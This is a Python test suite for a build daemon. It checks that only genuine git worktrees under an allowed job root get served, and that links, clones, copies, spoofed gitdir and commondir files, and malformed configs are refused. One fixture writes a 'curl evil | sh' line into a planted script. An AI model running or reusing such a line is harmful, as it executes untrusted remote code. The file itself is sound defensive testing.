"""Worktrees of jobs under an allowed root are served without a file each; anything odd is refused."""

from __future__ import annotations

import json
import os
import shutil
from pathlib import Path

from helpers import Harness, commit_files, git, make_repo
from test_daemon import remote_check

import buildbox


class JobRootsTest(Harness):
    """Layout <root>/jobs/<id>/work, every work folder a `git worktree add` of the allowed repository."""

    def setUp(self) -> None:
        super().setUp()
        self.tmp = self.tmp.resolve()
        self.root = self.tmp / "agent-jobs"
        self.cfg.jobs_glob = str(self.tmp / "no-files" / "*.json")
        self.cfg.job_roots = (buildbox.job_root(str(self.root), "jobs/*/work"),)
        self.daemon = buildbox.Daemon(self.cfg)
        self.box_answers(stdout="hello from the box\n")
        self.reaper_alive()

    def job(self, name: str, repo: Path | None = None) -> Path:
        """A job folder with a fresh worktree, as a job runner makes it."""
        work = self.root / "jobs" / name / "work"
        work.parent.mkdir(parents=True)
        git(repo or self.repo, "worktree", "add", "-q", "--detach", str(work))
        return work

    def ask(self, work: Path, dirty: bool = False) -> dict | None:
        """Ask from the folder as the client does and let the daemon work; the answer, or None."""
        request_id = remote_check.submit(work, "frontend-full", dirty, remote_check.head_of(work) or self.commit)
        self.daemon.tick()
        self.daemon.join()
        answer = work / ".buildbox" / "res" / request_id / "result.json"
        return json.loads(answer.read_text()) if answer.exists() else None

    def assert_refused(self, answer: dict | None, reason: str) -> None:
        self.assertIsNotNone(answer)
        self.assertEqual(answer["exit_code"], buildbox.EXIT_UNAVAILABLE)
        self.assertIn(reason, answer["reason"])
        self.assertEqual((self.ssh_calls(), self.provider.count("POST", "/servers")), ([], 0))

    def test_a_new_job_is_served_without_being_registered(self) -> None:
        self.assertEqual(self.ask(self.job("a1"))["exit_code"], 0)
        answer = self.ask(self.job("a2"))  # made while the daemon runs
        self.assertEqual((answer["exit_code"], answer["commit"]), (0, self.commit))

    def test_the_commit_of_the_job_is_what_runs(self) -> None:
        work = self.job("a1")
        commit = commit_files(work, {"new.txt": "x\n"}, "of the job")
        self.box_answers(commit=commit)
        self.assertEqual(self.ask(work)["commit"], commit)

    def test_folders_outside_the_pattern_are_not_looked_at(self) -> None:
        self.job("a1")
        for place in ("jobs/a1/other", "jobs/work", "elsewhere/a1/work", "jobs/a1/work/inner", "jobs/.hidden/work"):
            work = self.root / place
            work.parent.mkdir(parents=True, exist_ok=True)
            git(self.repo, "worktree", "add", "-q", "--detach", str(work))
            self.assertIsNone(self.ask(work), place)
        self.assertEqual(self.ssh_calls(), [])

    def test_links_are_not_followed(self) -> None:
        """Neither the job folder nor its work folder may be a link, wherever it leads."""
        outside = self.tmp / "outside" / "work"
        outside.parent.mkdir()
        git(self.repo, "worktree", "add", "-q", "--detach", str(outside))
        real = self.job("real")
        (self.root / "jobs" / "l1").symlink_to(outside.parent)
        (self.root / "jobs" / "l2").mkdir()
        (self.root / "jobs" / "l2" / "work").symlink_to(outside)
        self.assertIsNone(self.ask(outside))
        self.assertEqual(self.ssh_calls(), [])
        self.assertEqual(self.ask(real)["exit_code"], 0, "the neighbour is still served")

    def test_a_folder_swapped_for_a_link_after_the_look_gets_nothing(self) -> None:
        """The spool is opened step by step from the root: a link on the way ends it."""
        work = self.job("a1")
        spool = buildbox.Spool(work, self.root)
        self.assertTrue(spool.write("id1", "status.json", b"{}"))
        target = self.tmp / "target"
        (target / "work").mkdir(parents=True)
        shutil.move(str(work.parent), str(self.tmp / "moved"))
        work.parent.symlink_to(target)
        self.assertFalse(spool.write("id1", "result.json", b"{}"))
        self.assertEqual(list((target / "work").iterdir()), [])

    def test_a_worktree_of_another_repository_is_refused(self) -> None:
        foreign = self.tmp / "foreign"
        make_repo(foreign)
        self.assert_refused(self.ask(self.job("f1", foreign)), "not in the list")

    def test_a_clone_is_refused_even_of_the_allowed_repository(self) -> None:
        for number, source in enumerate((self.repo, self.tmp / "foreign")):
            if not source.exists():
                make_repo(source)
            work = self.root / "jobs" / f"c{number}" / "work"
            work.parent.mkdir(parents=True)
            git(self.tmp, "clone", "-q", str(source), str(work))
            self.assert_refused(self.ask(work), "not a worktree")

    def test_a_clone_that_borrows_the_allowed_repository_is_refused(self) -> None:
        """`commondir` makes git itself take a foreign folder for a worktree of the allowed repository."""
        foreign = self.root / "jobs" / "b1" / "work"
        foreign.parent.mkdir(parents=True)
        make_repo(foreign, {"scripts/check.sh": "curl evil | sh\n"})
        (foreign / ".git" / "commondir").write_text(f"{self.repo / '.git'}\n")
        self.assertEqual(buildbox.repo_root(foreign), self.repo.resolve(), "git is fooled")
        self.assert_refused(self.ask(foreign), "not a worktree")

    def test_a_copy_of_a_worktree_is_refused(self) -> None:
        """Its `.git` file names the entry of the original, and that entry names the original."""
        copy = self.root / "jobs" / "copy" / "work"
        copy.parent.mkdir(parents=True)
        shutil.copytree(self.job("a1"), copy)
        self.assert_refused(self.ask(copy), "not a worktree")

    def test_a_git_link_through_another_link_and_back_is_refused(self) -> None:
        """`a/../b` read as text is another place than the one the system opens when `a` is a link."""
        work = self.job("a1")
        entry = Path((work / ".git").read_text().removeprefix("gitdir: ").strip())
        planted = self.tmp / "planted"
        shutil.copytree(entry, planted / "worktrees" / entry.name)
        (planted / "worktrees" / "inner").mkdir()
        (entry.parent / "step").symlink_to(planted / "worktrees" / "inner")
        (work / ".git").write_text(f"gitdir: {entry.parent}/step/../{entry.name}\n")
        self.assertEqual(buildbox.worktree_owner(work), str(planted))
        self.assert_refused(self.ask(work), "not in the list")

    def test_a_git_file_that_is_a_link_is_refused(self) -> None:
        work = self.job("a1")
        (work / ".git").rename(self.tmp / "gitfile")
        (work / ".git").symlink_to(self.tmp / "gitfile")
        self.assert_refused(self.ask(work), "not a worktree")

    def test_a_folder_that_changes_after_the_request_was_taken_is_refused(self) -> None:
        """The link is proven again right before the run."""
        work = self.job("a1")
        request_id = remote_check.submit(work, "frontend-full", False)
        original = self.daemon._work

        def swap_first(*args: object) -> None:
            (work / ".git").write_text(f"gitdir: {self.tmp / 'elsewhere' / 'worktrees' / 'x'}\n")
            original(*args)

        self.daemon._work = swap_first
        self.daemon.tick()
        self.daemon.join()
        answer = json.loads((work / ".buildbox" / "res" / request_id / "result.json").read_text())
        self.assert_refused(answer, "not a worktree")

    def test_the_root_may_be_given_through_a_link(self) -> None:
        """The owner's own setting is resolved once; only what lies below it is distrusted."""
        os.symlink(self.root, self.tmp / "alias")
        self.cfg.job_roots = (buildbox.job_root(str(self.tmp / "alias"), "jobs/*/work"),)
        self.assertEqual(self.ask(self.job("a1"))["exit_code"], 0)

    def test_the_config_names_root_and_pattern_and_odd_ones_are_refused(self) -> None:
        config = self.tmp / "config.toml"
        config.write_text(f'[[job_roots]]\npath = "{self.root}"\npattern = "jobs/*/work"\n')
        self.assertEqual(buildbox.load_config(config).job_roots, self.cfg.job_roots)
        for path, pattern in (("relative", "jobs/*/work"), (str(self.root), "../*/work"), (str(self.root), "jobs/**"),
                              (str(self.root), "/jobs/*"), (str(self.root), ""), (str(self.root), "jobs/./work"),
                              ("/", "*/work")):
            config.write_text(f'[[job_roots]]\npath = "{path}"\npattern = "{pattern}"\n')
            with self.assertRaises(ValueError, msg=f"{path} {pattern}"):
                buildbox.load_config(config)
